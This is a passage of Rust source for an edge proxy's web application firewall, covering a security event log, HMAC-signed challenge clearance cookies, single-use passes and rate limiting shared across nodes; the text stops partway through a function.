//! Web application firewall: custom rules, rate limiting, a managed ruleset
//! for common attacks, a JavaScript challenge and the security event log.

use crate::expr::ReqInfo;
use crate::store::ZoneSnap;
use ring::hmac;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, VecDeque};
use std::net::IpAddr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

const MAX_EVENTS: usize = 5000;
/// Events a replica holds for the primary while it cannot be reached.
const MAX_OUTBOX: usize = 2000;
pub const CLEARANCE_SECS: u64 = 1800;
/// An origin that keeps failing is logged once per this many seconds (per zone, host and status).
const ORIGIN_ERROR_EVERY: u64 = 60;
pub const CLEARANCE_COOKIE: &str = "fucf_clearance";
/// A JS challenge's pass beside one with a click, which it does not replace.
pub const CLEARANCE_COOKIE_JS: &str = "fucf_clearance_js";

/// How long the pass of a rule that challenges every time waits for its request.
pub const ONCE_SECS: u64 = 120;

/// The cookie of the pass for one request of a rule (see [`Waf::once_cookie`]).
pub fn once_cookie_name(rule_id: &str) -> String {
    let id: String = rule_id.chars().filter(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '-').take(64).collect();
    format!("fucf_once_{id}")
}

/// The most cookies of one kind that are read in a request.
pub(super) const MOST_TOKENS: usize = 4;
/// How far ahead the clock of the node that made such a pass may be.
const ONCE_SKEW: u64 = 5;

/// The cookie beside a clearance's own (`beside`) that lets the visitor's
/// address of the other family in (see [`super::passes`]).
pub fn pair_cookie_name(beside: &str) -> String {
    format!("{beside}_pair")
}

/// A pass for one request that a request carries, its signature checked.
pub struct OncePass {
    /// What it is known by once it is used.
    pub key: String,
    pub until: u64,
    /// The node to ask about it; none for a pass of a node from before there were two addresses.
    pub made: Option<super::passes::Made>,
    /// It comes from the address the check was passed from (else from the other family).
    pub first_address: bool,
}

/// What the rules say of a request, and the events that are to be written if that stands.
pub struct Checked {
    pub verdict: Verdict,
    events: Vec<Event>,
}

fn unhex(h: &str) -> Option<Vec<u8>> {
    if h.len() % 2 != 0 {
        return None;
    }
    (0..h.len() / 2).map(|i| h.get(i * 2..i * 2 + 2).and_then(|b| u8::from_str_radix(b, 16).ok())).collect()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Event {
    pub ray_id: String,
    pub occurred_at: String,
    pub zone_id: String,
    /// `firewall`, `sign_in`, `api_shield`, `ai_bots`, `bot_fight`, `scraping`, `pentest_guard`, `ratelimit`, `managed`,
    /// `vuln_patch` (crate::vulnpatch; the rule id is the CVE) or `security_level`.
    pub source: String,
    pub rule_id: String,
    pub description: String,
    pub action: String,
    pub client_ip: String,
    /// ISO country code of the client, empty when unknown.
    #[serde(default)]
    pub country: String,
    /// Edge node that handled the request; empty for this node itself.
    #[serde(default)]
    pub node: String,
    pub host: String,
    pub method: String,
    pub uri: String,
    pub user_agent: String,
    /// The client's network (0 when unknown).
    #[serde(default)]
    pub asn: i64,
    /// The threat score of the client's address (see super::reputation).
    #[serde(default)]
    pub threat: i64,
    /// A managed rule hit not sure enough to count towards the automatic
    /// firewall (see super::wafscore::Hit::confident).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub weak: bool,
}

/// What the edge should do with a request.
#[derive(Debug, Clone, PartialEq)]
pub enum Verdict {
    Pass,
    /// A firewall `skip` rule matched: everything after it is skipped, the
    /// security level, rate limits, managed rules and the waiting room.
    Skipped,
    Block { rule_id: String },
    RateLimited { retry_after: u64 },
    /// The human check (see `super::challenge`); `click`: it always asks for
    /// a click; `once`: the rule that asks for it on every request (its id),
    /// whose pass is good for the next request alone (see [`Waf::once_cookie`]).
    Challenge { click: bool, once: Option<String> },
}

// ------------------------------------------------------ managed rules ----

/// The managed rule a request trips with the default settings (medium
/// sensitivity, no exceptions), as `(id, description)`; see super::wafscore.
pub fn managed_match(info: &ReqInfo, body: Option<&[u8]>) -> Option<(String, String)> {
    super::wafscore::check(info, body, &crate::items::Settings::default()).map(|h| (h.rule, h.description))
}

// ---------------------------------------------------------------- waf ----

const MAX_COUNTERS: usize = 100_000;

/// What [`prune_counters`] brings the counters down to: well below
/// [`MAX_COUNTERS`], so that it runs again only after many new keys.
const PRUNE_TO: usize = MAX_COUNTERS / 4 * 3;

/// Make room among the rate limit counters: first those whose window is
/// over (each by its own rule's period), then, when a flood of keys still
/// fills them, only the counters of the rules with the most of them (the
/// largest first, as many as it takes), so that a flood against one zone's
/// rule never resets another zone's counts.
fn prune_counters(counters: &mut HashMap<(String, String), Counter>, now: Instant) {
    counters.retain(|_, c| counter_lives(c, now));
    if counters.len() <= PRUNE_TO {
        return;
    }
    let mut per_rule: HashMap<&str, usize> = HashMap::new();
    for (rule, _) in counters.keys() {
        *per_rule.entry(rule.as_str()).or_default() += 1;
    }
    let mut per_rule: Vec<(&str, usize)> = per_rule.into_iter().collect();
    per_rule.sort_unstable_by_key(|(_, n)| std::cmp::Reverse(*n));
    let mut excess = counters.len() - PRUNE_TO;
    let mut top = std::collections::HashSet::new();
    for (rule, n) in per_rule {
        if excess == 0 {
            break;
        }
        top.insert(rule.to_string());
        excess = excess.saturating_sub(n);
    }
    // their clients over the limit stay blocked, unless they alone are too many
    counters.retain(|(rule, _), c| !top.contains(rule) || c.blocked_until.is_some_and(|b| b > now));
    if counters.len() > PRUNE_TO {
        counters.retain(|(rule, _), _| !top.contains(rule));
    }
}

/// Its window is not over, or it holds its client back.
fn counter_lives(c: &Counter, now: Instant) -> bool {
    c.blocked_until.is_some_and(|b| b > now) || now.saturating_duration_since(c.window_start) < c.period
}

struct Counter {
    window_start: Instant,
    /// When the window started (unix seconds): the other nodes are told when it ends.
    started: u64,
    count: u32,
    blocked_until: Option<Instant>,
    /// The rule's period (zero for a block another node told of).
    period: Duration,
}

/// A client over a rate limit, as the nodes tell each other: the rule, what
/// the client is counted under, and until when (unix seconds).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Block {
    pub rule: String,
    pub key: String,
    pub until: u64,
}

/// Blocks shorter than this are over before another node hears of them.
const SHARED_BLOCK_SECS: u64 = 10;

#[derive(Default)]
struct Journal {
    events: VecDeque<Event>,
    /// Logged here and not yet handed to the primary (replicas only).
    outbox: VecDeque<Event>,
    dirty: bool,
}

pub struct Waf {
    journal: Mutex<Journal>,
    /// This node reports its outbox to peers.
    reporting: AtomicBool,
    /// `accelerate` mode: keep only the outbox, skipping 5,000-event journal in RAM.
    outbox_only: AtomicBool,
    counters: Mutex<HashMap<(String, String), Counter>>,
    /// Clients put over a limit here, not yet told to the other nodes.
    blocks_out: Mutex<Vec<Block>>,
    /// When an origin error was last logged, per (zone, host, status).
    origin_logged: Mutex<HashMap<(String, String, u16), u64>>,
    /// Who reads too many pages (see super::scrapelimit).
    pub(super) scrape: super::scrapelimit::ScrapeLimit,
    /// The rate limit counts of the other nodes, and the hottest here for them.
    fleet: super::fleetrate::FleetRate,
    key: std::sync::RwLock<hmac::Key>,
    /// A key whose clearances are still taken, not made (see [`Waf::also_taking`]).
    former: Option<hmac::Key>,
    /// Failed answers to the human check per address (see super::challenge::strike).
    pub(super) strikes: Mutex<HashMap<String, (u32, u64)>>,
    /// The passes this node made, and what it heard of others' (see super::passes).
    pub(super) passes: super::passes::Passes,
    /// The WebSockets such a rule let in, which may come back (see super::reopen).
    pub reopen: Arc<super::reopen::Reopen>,
    /// Passes of rules that challenge every time already used (on this node).
    pub(super) once_spent: super::widget::Replay,
    /// Who tried an attack lately (see super::pentestguard).
    pub(super) attackers: super::pentestguard::Attackers,
}

pub(super) fn unix_now() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

impl Waf {
    /// A WAF whose challenge clearances are only valid for this process.
    #[cfg(test)]
    pub fn new() -> Self {
        let rng = ring::rand::SystemRandom::new();
        Waf::with_key(hmac::Key::generate(hmac::HMAC_SHA256, &rng).expect("system RNG"))
    }

    /// A WAF whose challenge clearances are derived from `secret`: every node
    /// started with the same secret accepts them, and they survive restarts.
    pub fn with_secret(secret: &[u8]) -> Self {
        Waf::with_key(Self::derive(secret))
    }

    fn derive(secret: &[u8]) -> hmac::Key {
        let derived = hmac::sign(&hmac::Key::new(hmac::HMAC_SHA256, b"fucf challenge clearance"), secret);
        hmac::Key::new(hmac::HMAC_SHA256, derived.as_ref())
    }

    /// The same, also taking (never making) what was made with `former`:
    /// the clearances, widget tokens and admissions nodes made with the
    /// fleet's token before they had the edge secret (crate::fleetkey).
    pub fn also_taking(mut self, former: Option<&[u8]>) -> Self {
        self.former = former.map(Self::derive);
        self
    }

    /// The keys a MAC is checked with: this node's, then the former one.
    fn keys(&self) -> impl Iterator<Item = hmac::Key> {
        std::iter::once(self.key()).chain(self.former.clone())
    }

    fn key(&self) -> hmac::Key {
        self.key.read().unwrap().clone()
    }

    /// The edge secret was renewed (crate::fleetkey): what was made with the
    /// one before counts no more, and visitors are checked again.
    pub fn renew_secret(&self, secret: &[u8]) {
        *self.key.write().unwrap() = Self::derive(secret);
    }

    fn with_key(key: hmac::Key) -> Self {
        Waf {
            journal: Mutex::default(),
            reporting: AtomicBool::new(false),
            outbox_only: AtomicBool::new(false),
            counters: Mutex::default(),
            blocks_out: Mutex::default(),
            origin_logged: Mutex::default(),
            scrape: Default::default(),
            fleet: Default::default(),
            key: std::sync::RwLock::new(key),
            former: None,
            strikes: Mutex::default(),
            passes: Default::default(),
            reopen: Default::default(),
            once_spent: super::widget::Replay::new(200_000),
            attackers: Default::default(),
        }
    }

    pub fn set_outbox_only(&self) {
        self.outbox_only.store(true, Ordering::Relaxed);
        self.reporting.store(true, Ordering::Relaxed);
    }

    /// An accelerate node, which writes nothing down.
    pub(super) fn keeps_no_file(&self) -> bool {
        self.outbox_only.load(Ordering::Relaxed)
    }

    /// Newest first.
    pub fn events(&self, zone_id: &str, limit: usize) -> Vec<Event> {
        let journal = self.journal.lock().unwrap();
        let mut out: Vec<&Event> = journal.events.iter().filter(|e| e.zone_id == zone_id).collect();
        // events of other nodes arrive in batches: order by time, not by arrival
        out.sort_by(|a, b| b.occurred_at.cmp(&a.occurred_at));
        out.into_iter().take(limit).cloned().collect()
    }

    /// How often each rule of `source` hit in the events kept here for
    /// `zones`, by rule id: the count and when it last hit.
    pub fn rule_hits(&self, source: &str, zones: &[String]) -> HashMap<String, (u64, String)> {
        let journal = self.journal.lock().unwrap();
        let mut out: HashMap<String, (u64, String)> = HashMap::new();
        for e in journal.events.iter().filter(|e| e.source == source && zones.contains(&e.zone_id)) {
            let entry = out.entry(e.rule_id.clone()).or_default();
            entry.0 += 1;
            if e.occurred_at > entry.1 {
                entry.1 = e.occurred_at.clone();
            }
        }
        out
    }

    /// Start keeping an outbox of what is logged, for [`Waf::take_outbox`].
    pub fn set_reporting(&self) {
        self.reporting.store(true, Ordering::Relaxed);
    }

    /// How many events wait in the outbox.
    pub fn outbox_len(&self) -> usize {
        self.journal.lock().unwrap().outbox.len()
    }

    /// Events logged since the last call, for delivery to the primary.
    pub fn take_outbox(&self) -> Vec<Event> {
        std::mem::take(&mut self.journal.lock().unwrap().outbox).into()
    }

    /// Primary side: add the events `node` logged.
    pub fn absorb(&self, node: &str, events: Vec<Event>) {
        if events.is_empty() {
            return;
        }
        let mut journal = self.journal.lock().unwrap();
        for mut event in events {
            event.node = node.to_string();
            journal.events.push_back(event);
        }
        let excess = journal.events.len().saturating_sub(MAX_EVENTS);
        journal.events.drain(..excess);
        journal.dirty = true;
    }

    /// Read back the events saved by [`Waf::save`].
    pub fn load(&self, path: &std::path::Path) {
        let Ok(bytes) = std::fs::read(path) else { return };
        match serde_json::from_slice::<VecDeque<Event>>(&bytes) {
            Ok(events) => self.journal.lock().unwrap().events = events,
            Err(e) => tracing::warn!("ignoring unreadable security event file {}: {e}", path.display()),
        }
    }

    /// Write the event log to `path` if it changed since the last save.
    /// Serialization and disk I/O run outside `journal: Mutex`.
    pub fn save(&self, path: &std::path::Path) -> std::io::Result<()> {
        if self.outbox_only.load(Ordering::Relaxed) {
            return Ok(());
        }
        let events = {
            let mut journal = self.journal.lock().unwrap();
            if !journal.dirty {
                return Ok(());
            }
            journal.dirty = false;
            journal.events.clone()
        };
        let bytes = serde_json::to_vec(&events).map_err(std::io::Error::other)?;
        let tmp = path.with_extension("json.tmp");
        if let Err(e) = std::fs::write(&tmp, bytes).and_then(|_| std::fs::rename(&tmp, path)) {
            self.journal.lock().unwrap().dirty = true;
            return Err(e);
        }
        Ok(())
    }

    /// The lists the visitor's address is on, as ` (tor, datacenter)`.
    fn listed(info: &ReqInfo) -> String {
        if info.threat_reasons.is_empty() { String::new() } else { format!(" ({})", info.threat_reasons.join(", ")) }
    }

    pub(super) fn log(&self, zone: &ZoneSnap, info: &ReqInfo, ray: &str, source: &'static str, rule: (&str, &str), action: &str) {
        self.record(Self::event(zone, info, ray, source, rule, action));
    }

    pub(super) fn event(zone: &ZoneSnap, info: &ReqInfo, ray: &str, source: &'static str, rule: (&str, &str), action: &str) -> Event {
        Event {
            ray_id: ray.to_string(),
            occurred_at: crate::store::now(),
            zone_id: zone.zone.id.clone(),
            source: source.to_string(),
            rule_id: rule.0.to_string(),
            description: rule.1.to_string(),
            action: action.to_string(),
            client_ip: info.ip.map(|i| i.to_string()).unwrap_or_default(),
            country: info.country.clone(),
            node: String::new(),
            host: info.host.clone(),
            method: info.method.clone(),
            uri: info.uri().chars().take(2048).collect(),
            user_agent: info.header("user-agent").chars().take(512).collect(),
            asn: info.asn,
            threat: info.threat,
            weak: false,
        }
    }

    /// The origin of a site could not be reached (source `origin`). The
    /// description says what kind of failure it was and, where known, how to
    /// fix it: this is for the dashboard, visitors only see the kind. A
    /// failing origin is logged at most once a minute per host and status.
    #[allow(clippy::too_many_arguments)]
    pub fn origin_error(
        &self,
        zone_id: &str,
        ray: &str,
        status: u16,
        reason: super::Reason,
        hint: Option<&str>,
        host: &str,
        line: &str,
        ip: IpAddr,
        country: &str,
    ) {
        let now = unix_now();
        {
            let mut logged = self.origin_logged.lock().unwrap();
            if logged.len() > 10_000 {
                logged.retain(|_, at| now < *at + ORIGIN_ERROR_EVERY);
            }
            let key = (zone_id.to_string(), host.to_string(), status);
            if logged.get(&key).is_some_and(|at| now < at + ORIGIN_ERROR_EVERY) {
                return;
            }
            logged.insert(key, now);
        }
        // `line` is "<version> <method> <uri>"
        let mut parts = line.splitn(3, ' ').skip(1);
        let (method, uri) = (parts.next().unwrap_or_default(), parts.next().unwrap_or_default());
        let description = match hint {
            Some(hint) => format!("{}：{hint}", reason.zh),
            None => reason.zh.to_string(),
        };
        self.record(Event {
            ray_id: ray.to_string(),
            occurred_at: crate::store::now(),
            zone_id: zone_id.to_string(),
            source: "origin".to_string(),
            rule_id: status.to_string(),
            description,
            action: "origin_error".to_string(),
            client_ip: ip.to_string(),
            country: country.to_string(),
            node: String::new(),
            host: host.to_string(),
            method: method.to_string(),
            uri: uri.chars().take(2048).collect(),
            user_agent: String::new(),
            asn: 0,
            threat: 0,
            weak: false,
        });
    }

    fn record(&self, event: Event) {
        let mut journal = self.journal.lock().unwrap();
        if self.reporting.load(Ordering::Relaxed) {
            if journal.outbox.len() >= MAX_OUTBOX {
                journal.outbox.pop_front();
            }
            journal.outbox.push_back(event.clone());
        }
        if !self.outbox_only.load(Ordering::Relaxed) {
            if journal.events.len() >= MAX_EVENTS {
                journal.events.pop_front();
            }
            journal.events.push_back(event);
            journal.dirty = true;
        }
    }

    // ---- challenge clearance: `<expiry>.<hmac(zone|ip|expiry)>` ----

    #[cfg(test)]
    fn sign(&self, zone_id: &str, ip: IpAddr, expiry: u64) -> String {
        hex(hmac::sign(&self.key(), format!("{zone_id}|{ip}|{expiry}").as_bytes()).as_ref())
    }

    /// A MAC of `data` under the fleet's secret, hex.
    pub fn mac(&self, data: &str) -> String {
        hex(hmac::sign(&self.key(), data.as_bytes()).as_ref())
    }

    /// [`Waf::mac`] of `data` under each key this node checks with (its own
    /// first): for values made again from a MAC, not checked against one.
    pub fn macs(&self, data: &str) -> Vec<String> {
        self.keys().map(|key| hex(hmac::sign(&key, data.as_bytes()).as_ref())).collect()
    }

    /// Whether `mac_hex` is [`Waf::mac`] of `data`.
    pub fn mac_ok(&self, data: &str, mac_hex: &str) -> bool {
        let bytes: Option<Vec<u8>> = (0..mac_hex.len() / 2).map(|i| mac_hex.get(i * 2..i * 2 + 2).and_then(|h| u8::from_str_radix(h, 16).ok())).collect();
        mac_hex.len() == 64 && bytes.is_some_and(|m| self.keys().any(|key| hmac::verify(&key, data.as_bytes(), &m).is_ok()))
    }

    /// A clearance for the zone and the address alone, as nodes before the
    /// browser-bound one made it (still accepted: see [`Waf::has_clearance`]).
    #[cfg(test)]
    pub fn clearance_token(&self, zone_id: &str, ip: IpAddr) -> String {
        let expiry = unix_now() + CLEARANCE_SECS;
        format!("{expiry}.{}", self.sign(zone_id, ip, expiry))
    }

    /// A clearance for the zone, the address and the browser (its
    /// User-Agent), of a grade: `managed` when the visitor passed with a
    /// click (the managed challenge), else the JS challenge's. A managed
    /// clearance also lets the visitor through JS challenges, a JS one does
    /// not let it through managed ones; a cookie that a browser earned does
    /// not let a script with another User-Agent through from the same
    /// address. Same shape as [`Waf::clearance_token`] (nodes that know only
    /// that one take it for a forgery, and challenge again).
    #[cfg(test)]
    pub fn clearance_for(&self, zone_id: &str, ip: IpAddr, ua: &str, managed: bool) -> String {
        self.clearance_until(zone_id, ip, ua, managed, unix_now() + CLEARANCE_SECS)
    }

    fn clearance_until(&self, zone_id: &str, ip: IpAddr, ua: &str, managed: bool, expiry: u64) -> String {
        let data = Self::clearance_data(zone_id, ip, expiry, ua, managed);
        format!("{expiry}.{}", hex(hmac::sign(&self.key(), data.as_bytes()).as_ref()))
    }

    fn clearance_data(zone_id: &str, ip: IpAddr, expiry: u64, ua: &str, managed: bool) -> String {
        format!("{zone_id}|{ip}|{expiry}|ua:{}|g:{}", super::challenge::ua_digest(ua), if managed { 'm' } else { 'j' })
    }

    /// A clearance, and what goes into the cookie beside it for the visitor's
    /// address of the other family: `<expiry>.<what it says of itself>-<m or
    /// j, the grade>.<hmac>`. `also`: that address, where the check showed
    /// it; `me`: this node's name.
    pub fn clearance_pair(&self, zone_id: &str, ip: IpAddr, also: Option<IpAddr>, ua: &str, managed: bool, me: &str) -> (String, String) {
        let expiry = unix_now() + CLEARANCE_SECS;
        let id = self.passes.issue(ip, also, expiry, false);
        let made = super::passes::Made { id, node: self.node_mark(me), v6: ip.is_ipv6() };
        let says = format!("{}-{}", made.text(), if managed { 'm' } else { 'j' });
        let mac = self.mac(&Self::pair_data(zone_id, ua, expiry, &says));
        (self.clearance_until(zone_id, ip, ua, managed, expiry), format!("{expiry}.{says}.{mac}"))
    }

    fn pair_data(zone_id: &str, ua: &str, expiry: u64, says: &str) -> String {
        format!("fcf-pair|{zone_id}|{}|{expiry}|{says}", super::challenge::ua_digest(ua))
    }

    /// The clearances of this grade the request carries that were earned over
    /// the other family than it comes by, and until when they are good:
    /// whether for its address, the node that made them says (see super::passes).
    pub(super) fn pairs(&self, zone_id: &str, info: &ReqInfo, managed: bool) -> Vec<(super::passes::Made, u64)> {
        let Some(ip) = info.ip else { return Vec::new() };
        self.pair_tokens(zone_id, info, managed).into_iter().filter(|(made, _)| made.v6 != ip.is_ipv6()).collect()
    }

    /// The request without its clearances.
    pub(super) fn without_clearance(info: &ReqInfo) -> ReqInfo {
        let mut bare = info.clone();
        let clears = |name: &str| [CLEARANCE_COOKIE, CLEARANCE_COOKIE_JS].iter().any(|n| name == *n || name == pair_cookie_name(n));
        for (_, value) in bare.headers.iter_mut().filter(|(name, _)| name == "cookie") {
            *value = value.split(';').map(str::trim).filter(|c| !clears(c.split_once('=').map_or("", |(name, _)| name))).collect::<Vec<_>>().join("; ");
        }
        bare
    }

    /// The clearances of this grade the request carries, whatever family they were earned over, each once.
    pub(super) fn pair_tokens(&self, zone_id: &str, info: &ReqInfo, managed: bool) -> Vec<(super::passes::Made, u64)> {
        let names = [CLEARANCE_COOKIE, CLEARANCE_COOKIE_JS].map(pair_cookie_name);
        let mut seen = std::collections::HashSet::new();
        info.header("cookie")
            .split(';')
            .filter_map(|c| c.trim().split_once('=').filter(|(name, _)| names.iter().any(|n| n == name)))
            .filter_map(|(_, token)| {
                let mut parts = token.splitn(3, '.');
                let (expiry, says, mac) = (parts.next()?, parts.next()?, parts.next()?);
                let expiry = expiry.parse::<u64>().ok().filter(|e| *e > unix_now())?;
                let (made, grade) = says.rsplit_once('-')?;
                if managed && grade != "m" || !self.mac_ok(&Self::pair_data(zone_id, info.header("user-agent"), expiry, says), mac) {
                    return None;
                }
                Some((super::passes::Made::read(made)?, expiry))
            })
            .filter(|(made, _)| seen.insert(made.id))
            .take(MOST_TOKENS)
            .collect()
    }

    /// How a pass names the node that made it: eight digits of a MAC of its name.
    pub(super) fn node_mark(&self, name: &str) -> String {
        self.mac(&format!("fcf-pass-node|{name}"))[..8].to_string()
    }

    pub(super) fn is_node(&self, mark: &str, name: &str) -> bool {
        self.macs(&format!("fcf-pass-node|{name}")).iter().any(|mac| mac[..8] == *mark)
    }

    /// Does the request carry a clearance good for a challenge of this
    /// grade (`managed`: one that asks for a click)?
    fn has_clearance(&self, zone_id: &str, info: &ReqInfo, managed: bool) -> bool {
        let Some(ip) = info.ip else { return false };
        let ua = info.header("user-agent");
        info.header("cookie")
            .split(';')
            .filter_map(|c| c.trim().split_once('=').filter(|(name, _)| [CLEARANCE_COOKIE, CLEARANCE_COOKIE_JS].contains(name)).map(|(_, token)| token))
            .any(|token| {
                let Some((expiry, mac)) = token.split_once('.') else { return false };
                let Ok(expiry) = expiry.parse::<u64>() else { return false };
                let Some(mac) = unhex(mac) else { return false };
                // a managed pass is good for both; a JS one for JS challenges alone. A clearance of
                // the address alone was made by a node from before the grades: taken for both until
                // it expires, as that node would (every node made upgraded, none are made any more)
                let mut good = vec![Self::clearance_data(zone_id, ip, expiry, ua, true), format!("{zone_id}|{ip}|{expiry}")];
                if !managed {
                    good.push(Self::clearance_data(zone_id, ip, expiry, ua, false));
                }
                expiry > unix_now() && self.keys().any(|key| good.iter().any(|d| hmac::verify(&key, d.as_bytes(), &mac).is_ok()))
            })
            || self.pairs(zone_id, info, managed).iter().any(|(made, _)| self.passes.heard(made.id, ip) == Some(true))
    }

    /// Does the visitor hold a clearance with a click, for this address or for theirs of the other family?
    pub(super) fn holds_click(&self, zone_id: &str, info: &ReqInfo) -> bool {
        self.has_clearance(zone_id, info, true) || !self.pairs(zone_id, info, true).is_empty()
    }

    /// Did the client pass the check lately (`click`: the one that asks for a click)?
    pub(super) fn passed(&self, zone_id: &str, info: &ReqInfo, click: bool) -> bool {
        self.has_clearance(zone_id, info, click)
    }

    // ---- passes good for one request (rules that challenge every time) ----

    /// The cookie a visitor gets for passing the challenge of a rule that
    /// challenges every time: its name and the value `<expiry>.<nonce>.<hmac>`,
    /// good for one request the rule matches within [`ONCE_SECS`], from this
    /// browser and this address, or the visitor's of the other family: the
    /// nonce is `<what the pass says of itself>-<hmac of that alone>` (see
    /// super::passes). To a node from before there were two addresses it is
    /// a nonce like any other. `also` and `me`: as in [`Waf::clearance_pair`].
    pub fn once_cookie(&self, zone_id: &str, rule_id: &str, ip: IpAddr, also: Option<IpAddr>, ua: &str, me: &str) -> (String, String) {
        let expiry = unix_now() + ONCE_SECS;
        let id = self.passes.issue(ip, also, expiry + ONCE_SKEW, true);
        let says = super::passes::Made { id, node: self.node_mark(me), v6: ip.is_ipv6() }.text();
        let nonce = format!("{says}-{}", self.mac(&Self::once_pair_data(zone_id, rule_id, ua, expiry, &says)));
        let mac = self.mac(&Self::once_data(zone_id, rule_id, ip, ua, expiry, &nonce));
        (once_cookie_name(rule_id), format!("{expiry}.{nonce}.{mac}"))
    }

    fn once_data(zone_id: &str, rule_id: &str, ip: IpAddr, ua: &str, expiry: u64, nonce: &str) -> String {
        format!("fcf-once|{zone_id}|{rule_id}|{ip}|{}|{expiry}|{nonce}", super::challenge::ua_digest(ua))
    }

    fn once_pair_data(zone_id: &str, rule_id: &str, ua: &str, expiry: u64, says: &str) -> String {
        format!("fcf-once-pair|{zone_id}|{rule_id}|{}|{expiry}|{says}", super::challenge::ua_digest(ua))
    }

    /// The passes for the rule that the request carries, signed and in time
    /// (used or not: see super::passes).
    pub(super) fn once_passes(&self, zone_id: &str, rule_id: &str, info: &ReqInfo) -> Vec<OncePass> {
        let Some(ip) = info.ip else { return Vec::new() };
        let (name, now, ua) = (once_cookie_name(rule_id), unix_now(), info.header("user-agent"));
        info.header("cookie")
            .split(';')
            .filter_map(|c| c.trim().strip_prefix(name.as_str())?.strip_prefix('='))
            .take(MOST_TOKENS)
            .filter_map(|token| {
                let mut parts = token.splitn(3, '.');
                let (expiry, nonce, mac) = (parts.next()?, parts.next()?, parts.next()?);
                let expiry = expiry.parse::<u64>().ok().filter(|e| *e > now && *e <= now + ONCE_SECS + ONCE_SKEW)?;
                let made = nonce
                    .rsplit_once('-')
                    .filter(|(says, mac)| self.mac_ok(&Self::once_pair_data(zone_id, rule_id, ua, expiry, says), mac))
                    .and_then(|(says, _)| super::passes::Made::read(says));
                let first_address = self.mac_ok(&Self::once_data(zone_id, rule_id, ip, ua, expiry, nonce), mac);
                if !first_address && made.as_ref().is_none_or(|m| m.v6 == ip.is_ipv6()) {
                    return None;
                }
                // (known by its number, which the pair's own signature vouches for)
                let known_by = made.as_ref().map_or(nonce.to_string(), |m| m.id.simple().to_string());
                Some(OncePass { key: format!("{zone_id}|{rule_id}|{known_by}"), until: expiry + ONCE_SKEW, made, first_address })
            })
            .collect()
    }

    // ---- rate limiting (fixed window per rule and client) ----

    /// Is the client over the limit of a rule already (this request not counted)?
    pub(super) fn limited(&self, rule_id: &str, key: &str) -> Option<u64> {
        let now = Instant::now();
        let until = self.counters.lock().unwrap().get(&(rule_id.to_string(), key.to_string()))?.blocked_until?;
        (until > now).then(|| (until - now).as_secs().max(1))
    }

    /// The clients held back under one of `rules`, and for how many seconds more.
    pub(super) fn held_back(&self, rules: &[&str]) -> Vec<(String, u64)> {
        let now = Instant::now();
        let counters = self.counters.lock().unwrap();
        let mut out: Vec<(String, u64)> = counters
            .iter()
            .filter(|((rule, _), _)| rules.contains(&rule.as_str()))
            .filter_map(|((_, key), c)| Some((key.clone(), c.blocked_until.filter(|until| *until > now)?.duration_since(now).as_secs().max(1))))
            .collect();
        out.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
        out
    }

    /// Hold a client back under `rule` for `secs`, on every node.
    pub(super) fn hold(&self, rule: &str, key: &str, secs: u64) {
        let block = Block { rule: rule.to_string(), key: key.to_string(), until: super::stats::now_secs() + secs };
        {
            // (room for this one, however many clients of the rate limits are counted)
            let mut counters = self.counters.lock().unwrap();
            if counters.len() > MAX_COUNTERS {
                prune_counters(&mut counters, Instant::now());
            }
        }
        self.absorb_blocks(std::slice::from_ref(&block));
        if secs >= SHARED_BLOCK_SECS && self.reporting.load(Ordering::Relaxed) {
            let mut out = self.blocks_out.lock().unwrap();
            if out.len() < MAX_OUTBOX {
                out.push(block);
            }
        }
    }

    /// What the other nodes counted of a client under `rule`; they are told
    /// this node's count when it is near `threshold`.
    pub(super) fn told_elsewhere(&self, rule: &str, key: &str, count: u32, threshold: u32, until: u64) -> u64 {
        let now = super::stats::now_secs();
        if self.reporting.load(Ordering::Relaxed) && super::fleetrate::worth_reporting(count, threshold) {
            self.fleet.note(rule, key, count, until, now);
        }
        self.fleet.remote(rule, key, now)
    }

    /// The answer to a request had this status: counted for the rate limits
    /// that count answers by their status (`status_codes`). The client that
    /// goes over such a limit is stopped from its next request on.
    pub fn answered(&self, zone: &ZoneSnap, info: &ReqInfo, status: u16, ray: &str) {
        let Some(ip) = info.ip else { return };
        for (rule, expr) in zone.rate_limits.iter().filter(|(r, _)| r.status_codes.contains(&status)) {
            if !expr.matches(info) {
                continue;
            }
            let key = rule.key(info, ip);
            let was = self.limited(&rule.meta.id, &key).is_some();
            if self.count(&rule.meta.id, &key, rule.threshold, rule.period, rule.mitigation_timeout).is_some() && !was {
                self.log(zone, info, ray, "ratelimit", (rule.meta.id.as_str(), rule.description.as_str()), &rule.action);
            }
        }
    }

    /// The clients this node put over a rate limit since the last call, for the other nodes.
    pub fn take_blocks(&self) -> Vec<Block> {
        std::mem::take(&mut *self.blocks_out.lock().unwrap())
    }

    /// Whether there is something of the rate limits to tell the other nodes
    /// that is of use only while it is fresh: a client just put over a limit,
    /// or one on its way there.
    pub fn rate_news(&self) -> bool {
        !self.blocks_out.lock().unwrap().is_empty() || self.fleet.has_news(super::stats::now_secs())
    }

    /// Clients another node put over a rate limit are over it here as well.
    pub fn absorb_blocks(&self, blocks: &[Block]) {
        let (now, unix) = (Instant::now(), super::stats::now_secs());
        // a client held back for scraping starts over: what the nodes counted of it is done with
        for block in blocks {
            if let Some(rule) = super::scrapelimit::counted_as(&block.rule) {
                self.fleet.forget(&rule, &block.key);
                self.scrape_held_elsewhere(block, unix);
            }
        }
        let mut counters = self.counters.lock().unwrap();
        if counters.len() > PRUNE_TO && !blocks.is_empty() {
            counters.retain(|_, c| counter_lives(c, now));
        }
        for block in blocks {
            let left = block.until.saturating_sub(unix).min(86400);
            if left == 0 || counters.len() > MAX_COUNTERS {
                continue;
            }
            let until = now + Duration::from_secs(left);
            let c = counters.entry((block.rule.clone(), block.key.clone())).or_insert(Counter { window_start: now, started: unix, count: 0, blocked_until: None, period: Duration::ZERO });
            if c.blocked_until.is_none_or(|have| have < until) {
                c.blocked_until = Some(until);
            }
